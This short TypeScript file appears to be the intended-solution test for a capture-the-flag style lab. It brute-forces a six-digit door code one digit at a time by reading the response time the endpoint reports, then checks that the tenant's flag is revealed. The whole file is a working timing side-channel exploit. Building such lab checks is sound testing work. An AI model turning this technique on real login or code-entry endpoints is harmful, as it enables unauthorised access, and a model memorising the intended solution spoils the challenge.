import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  let known = '';
  let r = await c.post('/api/door', { code: '000000' });
  for (let position = 0; position < 6 && r.status !== 200; position++) {
    for (let digit = 0; digit < 10; digit++) {
      r = await c.post('/api/door', { code: (known + digit).padEnd(6, '0') });
      if (r.status === 200 || r.json().ms >= 3 + (position + 1) * 40) {
        known += digit;
        break;
      }
    }
  }
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
